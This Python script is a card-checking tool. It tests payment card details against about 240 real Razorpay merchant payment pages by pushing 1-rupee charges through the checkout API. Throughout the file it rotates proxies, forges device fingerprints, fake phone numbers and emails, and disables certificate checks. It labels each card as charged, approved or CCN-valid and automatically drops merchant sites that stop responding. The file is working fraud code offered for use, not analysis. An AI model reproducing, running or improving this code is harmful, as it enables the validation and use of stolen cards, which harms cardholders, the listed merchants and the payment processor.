import requests, json, re, time, random, hashlib, string, secrets, base64, threading
from urllib.parse import quote
from fake_useragent import UserAgent
from faker import Faker

fake = Faker()

_dead_lock = threading.Lock()
_dead_fails: dict[str, int] = {}   # url → consecutive fail count
DEAD_THRESHOLD = 5                  # remove after this many consecutive failures

SITES = [
    "https://pages.razorpay.com/3-klink",
    "https://pages.razorpay.com/42Cards",
    "https://pages.razorpay.com/acer-skyper-pro-buy",
    "https://pages.razorpay.com/adhyanconsulting",
    "https://pages.razorpay.com/admighty",
    "https://pages.razorpay.com/ADSZIO",
    "https://pages.razorpay.com/advpaymentb2b",
    "https://pages.razorpay.com/Affirmations",
    "https://pages.razorpay.com/aguad-tickets",
    "https://pages.razorpay.com/AIVA",
    "https://pages.razorpay.com/altnews",
    "https://pages.razorpay.com/AquaBooking",
    "https://pages.razorpay.com/arkppayfeesonline",
    "https://pages.razorpay.com/arpitshah",
    "https://pages.razorpay.com/aryamurali",
    "https://pages.razorpay.com/avallp",
    "https://pages.razorpay.com/baligotrips",
    "https://pages.razorpay.com/band9ieltswithexercises",
    "https://pages.razorpay.com/bigsmallkidssauce1",
    "https://pages.razorpay.com/BihaniAcademy",
    "https://pages.razorpay.com/bluemask",
    "https://pages.razorpay.com/book-your-appointment",
    "https://pages.razorpay.com/boutique",
    "https://pages.razorpay.com/BPROOF",
    "https://pages.razorpay.com/bricsaconsulting",
    "https://pages.razorpay.com/bsps",
    "https://pages.razorpay.com/bssdonation",
    "https://pages.razorpay.com/burnbyniamyst",
    "https://pages.razorpay.com/BUSINESS-299",
    "https://pages.razorpay.com/BusinessRights-Gumasta",
    "https://pages.razorpay.com/buyacoffee",
    "https://pages.razorpay.com/buycard",
    "https://pages.razorpay.com/Buymeacoffe",
    "https://pages.razorpay.com/cfa-2-fees",
    "https://pages.razorpay.com/cfie",
    "https://pages.razorpay.com/chidiyaa",
    "https://pages.razorpay.com/CLATEng",
    "https://pages.razorpay.com/cocosysltd",
    "https://pages.razorpay.com/CONFEE",
    "https://pages.razorpay.com/costtrustprojects",
    "https://pages.razorpay.com/currentconservation",
    "https://pages.razorpay.com/dabbawala-lecture-fees",
    "https://pages.razorpay.com/dakshinachitraEntryTicket",
    "https://pages.razorpay.com/decodingdraupadicalendar2023",
    "https://pages.razorpay.com/DentalCreations",
    "https://pages.razorpay.com/devaayamwellness",
    "https://pages.razorpay.com/devcharitabletrust",
    "https://pages.razorpay.com/divyasardarnews",
    "https://pages.razorpay.com/djvm",
    "https://pages.razorpay.com/dlvpart",
    "https://pages.razorpay.com/dofc",
    "https://pages.razorpay.com/donate-for-gowseva",
    "https://pages.razorpay.com/donateanyamountrk",
    "https://pages.razorpay.com/donateeeducationaltechnologies",
    "https://pages.razorpay.com/donateforwnd",
    "https://pages.razorpay.com/DonateTheAlDente",
    "https://pages.razorpay.com/donut-bag",
    "https://pages.razorpay.com/draftsforadvocatesfb",
    "https://pages.razorpay.com/dtsubscriptionnewspaper",
    "https://pages.razorpay.com/eagle7media",
    "https://pages.razorpay.com/easykitprebooking",
    "https://pages.razorpay.com/edgelinktechnology",
    "https://pages.razorpay.com/ekundli",
    "https://pages.razorpay.com/engage",
    "https://pages.razorpay.com/ExcellenceOfficial",
    "https://pages.razorpay.com/fees-uncodemy",
    "https://pages.razorpay.com/filmwork1",
    "https://pages.razorpay.com/fnwf2025",
    "https://pages.razorpay.com/fopenfoall",
    "https://pages.razorpay.com/frdum",
    "https://pages.razorpay.com/GDWWL",
    "https://pages.razorpay.com/ghr2026",
    "https://pages.razorpay.com/gokarna-trip-march-2023",
    "https://pages.razorpay.com/goldenfresh",
    "https://pages.razorpay.com/GooglelinfoScraper",
    "https://pages.razorpay.com/goroga",
    "https://pages.razorpay.com/gstcornor",
    "https://pages.razorpay.com/HammerandSongBeerShopOTbX4HF",
    "https://pages.razorpay.com/hdadonation",
    "https://pages.razorpay.com/helpforcause",
    "https://pages.razorpay.com/helpinhumanity",
    "https://pages.razorpay.com/himalaya",
    "https://pages.razorpay.com/iahvgeneral",
    "https://pages.razorpay.com/ididntsayit-full-set",
    "https://pages.razorpay.com/iemdaily-pen",
    "https://pages.razorpay.com/igsss",
    "https://pages.razorpay.com/ihrccc-donate",
    "https://pages.razorpay.com/ikargos",
    "https://pages.razorpay.com/imedita-int-2026",
    "https://pages.razorpay.com/innovilla",
    "https://pages.razorpay.com/iPopstarLive",
    "https://pages.razorpay.com/iprcourse2",
    "https://pages.razorpay.com/IPRLLB",
    "https://pages.razorpay.com/jewellerybuddy",
    "https://pages.razorpay.com/jmschiguru",
    "https://pages.razorpay.com/kailash-mansarovar-yatra-2026",
    "https://pages.razorpay.com/kbcin",
    "https://pages.razorpay.com/kctiin",
    "https://pages.razorpay.com/khadc",
    "https://pages.razorpay.com/kshopy",
    "https://pages.razorpay.com/KundliAnalysis",
    "https://pages.razorpay.com/labhopping-desktop-calendar",
    "https://pages.razorpay.com/learnastrologyonline",
    "https://pages.razorpay.com/LetsChargeUpIndia",
    "https://pages.razorpay.com/MadpackersManaliparty",
    "https://pages.razorpay.com/mahakal-guide",
    "https://pages.razorpay.com/medhinilakeview",
    "https://pages.razorpay.com/medicalnotesbundle",
    "https://pages.razorpay.com/merakidiaries",
    "https://pages.razorpay.com/meshop",
    "https://pages.razorpay.com/mit-additional-fees",
    "https://pages.razorpay.com/mitu-international-fees",
    "https://pages.razorpay.com/model-f-pre-order",
    "https://pages.razorpay.com/MudgarBeginners",
    "https://pages.razorpay.com/NEETSheet",
    "https://pages.razorpay.com/newspaper",
    "https://pages.razorpay.com/ngomember",
    "https://pages.razorpay.com/outscalcertification",
    "https://pages.razorpay.com/parktickets",
    "https://pages.razorpay.com/paynow786",
    "https://pages.razorpay.com/pcgameshop",
    "https://pages.razorpay.com/pcvnfee",
    "https://pages.razorpay.com/peternaik",
    "https://pages.razorpay.com/pl_DljBccau7PNqCU/view",
    "https://pages.razorpay.com/pl_DQUd2v6xZItOQo/view",
    "https://pages.razorpay.com/pl_E1wV1olSSJ5VEP/view",
    "https://pages.razorpay.com/pl_Eko8alEva4dmfq/view",
    "https://pages.razorpay.com/pl_Ew3tJmUKVDFiqS/view",
    "https://pages.razorpay.com/pl_F8oZ7eZwsi9QSU/view",
    "https://pages.razorpay.com/pl_FhjOmB2c19oscS/view",
    "https://pages.razorpay.com/pl_FKECVKNHGtPDUa/view",
    "https://pages.razorpay.com/pl_FLOYnC1DOU2KyE/view",
    "https://pages.razorpay.com/pl_FpvQTKKTduggCT/view",
    "https://pages.razorpay.com/pl_G2gOu3rZWFjANF/view",
    "https://pages.razorpay.com/pl_GaFsJX6OWoWWjD/view",
    "https://pages.razorpay.com/pl_GhfEHgPjP3NKVS/view",
    "https://pages.razorpay.com/pl_GLtMsFFPTQcppW/view",
    "https://pages.razorpay.com/pl_GP8nGvKTW0l5KM/view",
    "https://pages.razorpay.com/pl_Hbu3tIAQiogCZy/view",
    "https://pages.razorpay.com/pl_HGA0G1mq7pRZLc/view",
    "https://pages.razorpay.com/pl_HlpbuOm8NccevX/view",
    "https://pages.razorpay.com/pl_HssrpluHBHvvMX/view",
    "https://pages.razorpay.com/pl_Hy637HncxCcA0b/view",
    "https://pages.razorpay.com/pl_IkMlROubOFCWOU/view",
    "https://pages.razorpay.com/pl_IPmeCbjQ7MRFc8/view",
    "https://pages.razorpay.com/pl_J1vTgGrsLKbLWy/view",
    "https://pages.razorpay.com/pl_J5KC7dWD1jLYOw/view",
    "https://pages.razorpay.com/pl_J7jQYpwkbcqrpt/view",
    "https://pages.razorpay.com/pl_JbSjVjQWYk3RAG/view",
    "https://pages.razorpay.com/pl_JC4YJXmjKDt1W8/view",
    "https://pages.razorpay.com/pl_JEPpKH6TJazJKu/view",
    "https://pages.razorpay.com/pl_JjfmMKKvsAcxoT/view",
    "https://pages.razorpay.com/pl_JolACuw2kxHeem/view",
    "https://pages.razorpay.com/pl_JSFqFJNfvx5nt0/view",
    "https://pages.razorpay.com/pl_KBHnXKSXYvo5Zc/view",
    "https://pages.razorpay.com/pl_KHfaCsYlGGBZKH/view",
    "https://pages.razorpay.com/pl_KI4jysKt9BKm8r/view",
    "https://pages.razorpay.com/pl_N5nc8qBhaj8Vid/view",
    "https://pages.razorpay.com/pl_Nitb9Nu1rvKcv3/view",
    "https://pages.razorpay.com/pl_NlNbXF0kvLW27H/view",
    "https://pages.razorpay.com/pl_NmcNl8EbBHhFqv/view",
    "https://pages.razorpay.com/pl_NMQlpQEk6A6WEK/view",
    "https://pages.razorpay.com/pl_NOma7ltAZC3IOy/view",
    "https://pages.razorpay.com/pl_O46ANPEIhFm0N0/view",
    "https://pages.razorpay.com/pl_O9SilCSisWIe9I/view",
    "https://pages.razorpay.com/pl_OIfztXgiUOyivL/view",
    "https://pages.razorpay.com/pl_Okk7mYfMzJZ2FX/view",
    "https://pages.razorpay.com/pl_OMDw6dmaIIUt6F/view",
    "https://pages.razorpay.com/pl_OwJGhATxs0rtck/view",
    "https://pages.razorpay.com/pl_P4wuicOMpdGZu2/view",
    "https://pages.razorpay.com/pl_P9moaIi27M4KQ9/view",
    "https://pages.razorpay.com/pl_PmPQYJYGt8wLLS/view",
    "https://pages.razorpay.com/pl_PZxbhpH78vjnL6/view",
    "https://pages.razorpay.com/pl_QAiNXd2RYv9DG6/view",
    "https://pages.razorpay.com/pl_QRCkxuoYVcp95H/view",
    "https://pages.razorpay.com/pl_QZQrMRDBfGLgta/view",
    "https://pages.razorpay.com/pl_R7rKLrmV3GnCna/view",
    "https://pages.razorpay.com/pl_R9xjDcGYg5XYDk/view?full_name=",
    "https://pages.razorpay.com/pl_RIbw5uN0FBp0Ye/view",
    "https://pages.razorpay.com/pl_RNnABN0aE1n7ie/view",
    "https://pages.razorpay.com/pl_ROY8wpLmthLBoD/view",
    "https://pages.razorpay.com/pl_Svw3J0EBezxTbA/view",
    "https://pages.razorpay.com/pl_T1ywWTfUYfw72Y/view",
    "https://pages.razorpay.com/pl_T8mxmTcrSFK9kh/view",
    "https://pages.razorpay.com/plutusiaspayment",
    "https://pages.razorpay.com/Postcards",
    "https://pages.razorpay.com/prachyam",
    "https://pages.razorpay.com/Pradeepjoshi-Gaaru-Appointment",
    "https://pages.razorpay.com/preorderboundlessbeauty",
    "https://pages.razorpay.com/PreorderManikyaBiography",
    "https://pages.razorpay.com/Pyhtbook",
    "https://pages.razorpay.com/quleiss",
    "https://pages.razorpay.com/rakeshtravel",
    "https://pages.razorpay.com/ram01",
    "https://pages.razorpay.com/rapid-response",
    "https://pages.razorpay.com/rupaifoundation",
    "https://pages.razorpay.com/saveourearth",
    "https://pages.razorpay.com/scrmp-award-regisration-fees",
    "https://pages.razorpay.com/sdatsnte",
    "https://pages.razorpay.com/SeacomSkillsU",
    "https://pages.razorpay.com/seemabhansalijain",
    "https://pages.razorpay.com/sewabharat",
    "https://pages.razorpay.com/skillmax",
    "https://pages.razorpay.com/skmarketinghub",
    "https://pages.razorpay.com/slalsnte",
    "https://pages.razorpay.com/smart-business-card",
    "https://pages.razorpay.com/smax",
    "https://pages.razorpay.com/soft2",
    "https://pages.razorpay.com/solitairemanali",
    "https://pages.razorpay.com/SoneKiChidiyaKoJagao",
    "https://pages.razorpay.com/ssmchTF",
    "https://pages.razorpay.com/startlaunchkit",
    "https://pages.razorpay.com/stores/cita",
    "https://pages.razorpay.com/sweat-donation",
    "https://pages.razorpay.com/symates33presets",
    "https://pages.razorpay.com/Tally_Prime",
    "https://pages.razorpay.com/tapovan",
    "https://pages.razorpay.com/tender-fees-aivc",
    "https://pages.razorpay.com/TextBoat-SMS-Trial-Package",
    "https://pages.razorpay.com/thailand2026",
    "https://pages.razorpay.com/thecoppershop",
    "https://pages.razorpay.com/theindianotes",
    "https://pages.razorpay.com/thelanguagexukvisa",
    "https://pages.razorpay.com/tow-inr",
    "https://pages.razorpay.com/trynbuy",
    "https://pages.razorpay.com/TtfN7NW",
    "https://pages.razorpay.com/twfmerchandise2022",
    "https://pages.razorpay.com/umer2024",
    "https://pages.razorpay.com/umweb2026",
    "https://pages.razorpay.com/upscwala",
    "https://pages.razorpay.com/uthishta",
    "https://pages.razorpay.com/util-bi",
    "https://pages.razorpay.com/veedu346",
    "https://pages.razorpay.com/vrajvrindavanbook",
    "https://pages.razorpay.com/walletrecharge",
    "https://pages.razorpay.com/wallstreet",
    "https://pages.razorpay.com/wcsc-Gurudakshina",
    "https://pages.razorpay.com/wecaremind-booking",
    "https://pages.razorpay.com/wildfoodzine2023",
    "https://pages.razorpay.com/wmc26",
    "https://pages.razorpay.com/workingdrawing",
    "https://pages.razorpay.com/wvpinternational",
    "https://pages.razorpay.com/xTUuNNwSSU",
    "https://pages.razorpay.com/youngmind",
    "https://pages.razorpay.com/yourownshopshoppingcenter",
    "https://pages.razorpay.com/ZappSeva",
    "https://pages.razorpay.com/Zomatodashboard",
]

AMO = 100  # 1 INR in paise
BUILD = "9cb57fdf457e44eac4384e182f925070ff5488d9"
BUILD_V1 = "715e3c0a534a4e4fa59a19e1d2a3cc3daf1837e2"

def _mark_site_dead(url: str):
    """Increment fail counter for a site; remove it from SITES if it crosses threshold."""
    with _dead_lock:
        _dead_fails[url] = _dead_fails.get(url, 0) + 1
        if _dead_fails[url] >= DEAD_THRESHOLD and url in SITES:
            SITES.remove(url)
            print(f"[RZP] Auto-removed dead site: {url}  (remaining: {len(SITES)})")

def _mark_site_alive(url: str):
    """Reset fail counter when a site responds successfully."""
    with _dead_lock:
        _dead_fails.pop(url, None)

def _pick_site():
    """Pick a random live site; raise if none left."""
    if not SITES:
        raise RuntimeError("All Razorpay sites are dead — add new ones to SITES list")
    return random.choice(SITES)



def _find_between(content, start, end):
    try:
        s = content.index(start) + len(start)
        e = content.index(end, s)
        return content[s:e]
    except ValueError:
        return ""

def _gen_indian_phone():
    return random.choice(['6','7','8','9']) + ''.join(str(random.randint(0,9)) for _ in range(9))

def _get_card_brand(cc):
    if cc.startswith("4"): return "visa"
    elif cc[:2] in ("51","52","53","54","55"): return "mastercard"
    elif cc[:2] in ("34","37"): return "amex"
    elif cc.startswith("6011") or cc.startswith("65"): return "discover"
    elif cc.startswith("35"): return "jcb"
    elif cc.startswith("62"): return "unionpay"
    return "unknown"

def check_card(cc_line, proxy=None, retries=4):
    """
    Check a card on Razorpay. Returns dict with keys:
      Response, Gate, Price, Charged, Approved, RazorpayResponse, FinalResponse
    """
    try:
        parts = cc_line.split("|")
        if len(parts) < 4:
            return {"Response": "Bad card format", "Gate": "Razorpay 1₹", "Price": "1₹",
                    "Charged": "False", "Approved": "False", "RazorpayResponse": "", "FinalResponse": ""}
        cc = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()[-2:]
        cvv = parts[3].strip()
    except:
        return {"Response": "Bad card format", "Gate": "Razorpay 1₹", "Price": "1₹",
                "Charged": "False", "Approved": "False", "RazorpayResponse": "", "FinalResponse": ""}

    year = int("20" + yy)
    brand = _get_card_brand(cc)

    proxies = None
    if proxy:
        p = proxy
        if '@' not in p:
            pts = p.split(':')
            if len(pts) == 4:
                p = f"{pts[2]}:{pts[3]}@{pts[0]}:{pts[1]}"
        if not p.startswith(('http','socks')):
            proxies = {"http": f"http://{p}", "https": f"http://{p}"}
        else:
            proxies = {"http": p, "https": p}

    last_err = "ERROR"
    for _ in range(retries):
        session = requests.Session()
        if proxies:
            session.proxies.update(proxies)
        try:
            h = hashlib.sha1(secrets.token_bytes(16)).hexdigest()
            ts = str(int(time.time() * 1000))
            rnd = str(random.randrange(10**8)).zfill(8)
            rzp_device_id = f"1.{h}.{ts}.{rnd}"
            BASE62 = string.ascii_letters + string.digits
            rzp_unified_session_id = ''.join(secrets.choice(BASE62) for _ in range(14))

            ua = UserAgent().chrome
            phone_full = "+91" + _gen_indian_phone()
            phone_short = phone_full[3:]
            email = fake.user_name() + "@gmail.com"

            url = _pick_site()
            try:
                resp_init = session.get(url, verify=False, timeout=20)
                if resp_init.status_code != 200:
                    _mark_site_dead(url)
                    last_err = f"site HTTP {resp_init.status_code}"
                    continue
            except Exception:
                _mark_site_dead(url)
                last_err = "site unreachable"
                continue
            try:
                json_text = re.search(r'var data = ({.*?});', resp_init.text, re.DOTALL).group(1)
                init_data = json.loads(json_text)
                kyid = init_data["key_id"]
                plink = init_data["payment_link"]["id"]
                pp_item = init_data["payment_link"]["payment_page_items"][0]
                ppid = pp_item["id"]
                item_amount = pp_item.get("item", {}).get("amount") or pp_item.get("amount") or AMO
                keyless_header = init_data.get("keyless_header")
                keyless_header_url = quote(keyless_header.encode('utf-8'), safe='')
                _mark_site_alive(url)  # site is good
            except Exception:
                _mark_site_dead(url)
                last_err = "site data parse failed"
                continue

            resp_order = session.post(
                f"https://api.razorpay.com/v1/payment_pages/{plink}/order",
                headers={'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json',
                         'Origin': 'https://pages.razorpay.com', 'Referer': 'https://pages.razorpay.com/', 'User-Agent': ua},
                json={'notes': {'comment': '', 'name': 'Hell King'},
                      'line_items': [{'payment_page_item_id': ppid, 'amount': item_amount}]},
                verify=False, timeout=30)

            try:
                order_data = json.loads(resp_order.text)
            except Exception:
                _mark_site_dead(url)
                last_err = f"order parse failed (HTTP {resp_order.status_code})"
                continue
            if "error" in order_data:
                err_desc = order_data["error"].get("description", "unknown")
                if any(k in err_desc.lower() for k in ["deactivated", "expired", "not found", "inactive"]):
                    _mark_site_dead(url)
                last_err = err_desc
                continue

            order_id = None
            if isinstance(order_data, dict):
                if "order" in order_data and isinstance(order_data["order"], dict):
                    order_id = order_data["order"].get("id")
                elif "id" in order_data and str(order_data.get("id", "")).startswith("order_"):
                    order_id = order_data["id"]
            if not order_id:
                last_err = "order_id not found"
                continue

            checkout_id = order_id.split("_")[1] if "_" in order_id else order_id

            params_public = {
                'traffic_env': 'production', 'build': BUILD, 'build_v1': BUILD_V1,
                'checkout_v2': '1', 'new_session': '1', 'keyless_header': keyless_header,
                'rzp_device_id': rzp_device_id, 'unified_session_id': rzp_unified_session_id,
            }
            resp_public = session.get('https://api.razorpay.com/v1/checkout/public', params=params_public,
                headers={'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                         'Referer': 'https://pages.razorpay.com/', 'User-Agent': ua},
                verify=False, timeout=30)

            sessid = _find_between(resp_public.text, 'window.session_token="', '";')
            if not sessid:
                m = re.search(r'session_token[\'"]?\s*[:=]\s*[\'"]([A-F0-9]{40,})[\'"]', resp_public.text)
                if m: sessid = m.group(1)
            if not sessid:
                last_err = "session_token not found"
                continue

            ref_url = (f"https://api.razorpay.com/v1/checkout/public?traffic_env=production&build={BUILD}"
                       f"&build_v1={BUILD_V1}&checkout_v2=1&new_session=1"
                       f"&unified_session_id={rzp_unified_session_id}&session_token={sessid}")

            params_pref = {'x_entity_id': order_id, 'session_token': sessid, 'keyless_header': keyless_header}
            json_pref = {
                'query': [{'resource': r} for r in ['checkout_version_config','merchant','merchant_features','downtime',
                    'customer','customer_tokens','truecaller','methods','experiments','offers','checkout_config',
                    'order','invoice','buyer_protection','personalization']],
                'query_params': {
                    'device_id': rzp_device_id, 'rtb_device_id': h, 'amount': item_amount,
                    'currency': 'INR', 'option_currency': 'INR', 'truecaller': False,
                    'qr_required': False, 'library': 'checkoutjs', 'platform': 'browser',
                    'order_id': order_id, 'payment_link_id': plink, 'contact': phone_full,
                }, 'action': 'get',
            }
            session.post('https://api.razorpay.com/v2/standard_checkout/preferences',
                params=params_pref,
                headers={'Accept': '*/*', 'Content-type': 'application/json', 'Origin': 'https://api.razorpay.com',
                         'Referer': ref_url, 'User-Agent': ua, 'x-session-token': sessid},
                data=json.dumps(json_pref), verify=False, timeout=30)

            data_co = {
                'notes[email]': email, 'notes[phone]': phone_short, 'payment_link_id': plink,
                'key_id': kyid, 'contact': phone_full, 'email': email, 'currency': 'INR',
                '_[integration]': 'payment_pages', '_[device.id]': rzp_device_id,
                '_[library]': 'checkoutjs', '_[library_src]': 'no-src', '_[current_script_src]': 'no-src',
                '_[platform]': 'browser', '_[env]': '', '_[is_magic_script]': 'false', '_[os]': 'windows',
                '_[shield][fhash]': h, '_[shield][tz]': '0', '_[device_id]': rzp_device_id,
                '_[build]': BUILD, '_[shield][os]': 'windows', '_[shield][platform]': 'browser',
                '_[shield][browser]': 'chrome', '_[request_index]': '0', 'amount': item_amount,
                'order_id': order_id, 'method': 'card', 'checkout_id': checkout_id,
            }
            resp_co_order = session.post('https://api.razorpay.com/v1/standard_checkout/checkout/order',
                params={'key_id': kyid, 'session_token': sessid, 'keyless_header': keyless_header},
                headers={'Accept': '*/*', 'Content-type': 'application/x-www-form-urlencoded',
                         'Origin': 'https://api.razorpay.com', 'Referer': ref_url, 'User-Agent': ua, 'x-session-token': sessid},
                data=data_co, verify=False, timeout=30)
            try:
                coid_local = json.loads(resp_co_order.text).get("checkout_id", checkout_id)
            except:
                coid_local = checkout_id

            payload_cb = {
                "identifiers": {"merchant": {"country": "IN"}, "card": {"country": "US", "dcc_blacklist": False, "network": brand}, "method": "card", "payment_currency": "INR"},
                "forex_charges": {"amount": item_amount, "currency": "INR", "filters": {"method": "card"}}
            }
            session.post(f"https://api.razorpay.com/payments_cross_border_live/v1/checkout/cb_flows?x_entity_id={order_id}&keyless_header={keyless_header_url}",
                headers={"Accept": "*/*", "Content-type": "application/json", "User-Agent": ua, "x-session-token": sessid,
                         "Origin": "https://api.razorpay.com", "Referer": ref_url},
                json=payload_cb, verify=False, timeout=30)

            token_create = base64.b64encode(json.dumps([{"name": "sardine", "metadata": {"session_id": coid_local}}], separators=(',', ':')).encode()).decode()
            data_create = {
                "user_risk_providers_token": token_create, 'notes[comment]': '', 'notes[email]': email,
                'notes[phone]': phone_short, 'notes[name]': 'Hell king', 'payment_link_id': plink, 'key_id': kyid,
                'contact': phone_full, 'email': email, 'currency': 'INR', '_[integration]': 'payment_pages',
                '_[checkout_id]': coid_local, '_[device.id]': rzp_device_id, '_[env]': '', '_[library]': 'checkoutjs',
                '_[library_src]': 'no-src', '_[current_script_src]': 'no-src', '_[is_magic_script]': 'false',
                '_[platform]': 'browser', '_[referer]': url, '_[shield][fhash]': h, '_[shield][tz]': '-330',
                '_[device_id]': rzp_device_id, '_[build]': BUILD, '_[shield][os]': 'windows',
                '_[shield][platform]': 'browser', '_[shield][browser]': 'chrome', '_[request_index]': '1',
                'amount': item_amount, 'order_id': order_id, 'method': 'card', 'card[number]': cc,
                'card[cvv]': cvv, 'card[name]': 'Hell King', 'card[expiry_month]': mm, 'card[expiry_year]': year,
                'save': '0', 'dcc_currency': 'INR',
            }
            resp_create = session.post('https://api.razorpay.com/v1/standard_checkout/payments/create/ajax',
                params={'x_entity_id': order_id, 'session_token': sessid, 'keyless_header': keyless_header},
                headers={'Accept': '*/*', 'Content-type': 'application/x-www-form-urlencoded',
                         'Origin': 'https://api.razorpay.com', 'Referer': ref_url, 'User-Agent': ua, 'x-session-token': sessid},
                data=data_create, verify=False, allow_redirects=True, timeout=30)

            razorpay_resp_text = resp_create.text[:500]

            try:
                if not resp_create.text or not resp_create.text.strip():
                    last_err = "Empty payment response"
                    continue
                if resp_create.status_code in (403, 429, 502, 503):
                    last_err = f"Blocked (HTTP {resp_create.status_code})"
                    _mark_site_dead(url)
                    continue
                try:
                    pay_json = json.loads(resp_create.text)
                except (json.JSONDecodeError, ValueError):
                    last_err = f"Non-JSON payment response (HTTP {resp_create.status_code})"
                    continue


                payment_id = pay_json.get("payment_id") or pay_json.get("id")

                if payment_id:
                    pid_clean = payment_id.split("_")[1] if "_" in payment_id else payment_id
                    headers_3ds = {"content-type": "application/x-www-form-urlencoded", "user-agent": ua}
                    session.post(f"https://api.razorpay.com/pg_router/v1/payments/{payment_id}/authenticate",
                        headers=headers_3ds, verify=False, timeout=30)
                    time.sleep(1)
                    browser_data = {
                        'browser[java_enabled]': 'false', 'browser[javascript_enabled]': 'true',
                        'browser[timezone_offset]': '0', 'browser[color_depth]': str(random.choice([24, 32])),
                        'browser[screen_width]': str(random.choice([1920, 1366, 1536, 1440])),
                        'browser[screen_height]': str(random.choice([1080, 768, 864, 900])),
                        'browser[language]': 'en-US', 'auth_step': '3ds2Auth'
                    }
                    session.post(f"https://api.razorpay.com/pg_router/v1/payments/{pid_clean}/authenticate",
                        headers=headers_3ds, data=browser_data, verify=False, timeout=30)

                    resp_final = session.get(
                        f"https://api.razorpay.com/v1/standard_checkout/payments/{payment_id}/cancel",
                        params={'key_id': kyid, 'session_token': sessid, 'keyless_header': keyless_header},
                        headers={'Accept': '*/*', 'Content-type': 'application/x-www-form-urlencoded',
                                 'Origin': 'https://api.razorpay.com', 'Referer': ref_url,
                                 'User-Agent': ua, 'x-session-token': sessid},
                        verify=False, timeout=30)

                    final_text = resp_final.text
                    final_resp_text = final_text[:500]
                    if not final_text or not final_text.strip():
                        return {"Response": "Empty final response", "Gate": "Razorpay 1₹", "Price": "1₹",
                                "Charged": "False", "Approved": "False",
                                "RazorpayResponse": razorpay_resp_text, "FinalResponse": ""}
                    try:
                        final_json = json.loads(final_text)
                    except (json.JSONDecodeError, ValueError):
                        return {"Response": final_text[:100].strip() or "Non-JSON response", "Gate": "Razorpay 1₹", "Price": "1₹",
                                "Charged": "False", "Approved": "False",
                                "RazorpayResponse": razorpay_resp_text, "FinalResponse": final_resp_text}

                    if "razorpay_payment_id" in final_text:
                        pid_final = final_json.get("razorpay_payment_id", "N/A")
                        return {"Response": f"Transaction Success | {pid_final}", "Gate": "Razorpay 1₹", "Price": "1₹",
                                "Charged": "True", "Approved": "False",
                                "RazorpayResponse": razorpay_resp_text, "FinalResponse": final_resp_text}
                    else:
                        error_desc = final_json.get("error", {}).get("description", "Unknown Error")
                        err_code = final_json.get("error", {}).get("reason", "N/A")
                        error_desc = error_desc.replace(" Try another payment method or contact your bank for details.", "")
                        msg_lower = error_desc.lower()

                        if any(k in msg_lower for k in ["insufficient account balance", "maximum transaction limit"]):
                            return {"Response": f"{error_desc} ({err_code})", "Gate": "Razorpay 1₹", "Price": "1₹",
                                    "Charged": "False", "Approved": "True",
                                    "RazorpayResponse": razorpay_resp_text, "FinalResponse": final_resp_text}
                        elif "cvv provided is incorrect" in msg_lower or "incorrect_cvv" in msg_lower:
                            return {"Response": f"CCN - {error_desc} ({err_code})", "Gate": "Razorpay 1₹", "Price": "1₹",
                                    "Charged": "False", "Approved": "True",
                                    "RazorpayResponse": razorpay_resp_text, "FinalResponse": final_resp_text}
                        else:
                            return {"Response": f"{error_desc} ({err_code})", "Gate": "Razorpay 1₹", "Price": "1₹",
                                    "Charged": "False", "Approved": "False",
                                    "RazorpayResponse": razorpay_resp_text, "FinalResponse": final_resp_text}
                else:
                    return {"Response": "Payment ID not found", "Gate": "Razorpay 1₹", "Price": "1₹",
                            "Charged": "False", "Approved": "False",
                            "RazorpayResponse": razorpay_resp_text, "FinalResponse": ""}
            except Exception as e:
                last_err = f"Error: {str(e)[:60]}"
                continue
        except Exception as e:
            last_err = str(e)[:80]
            time.sleep(1)

    return {"Response": last_err, "Gate": "Razorpay 1₹", "Price": "1₹",
            "Charged": "False", "Approved": "False", "RazorpayResponse": "", "FinalResponse": ""}
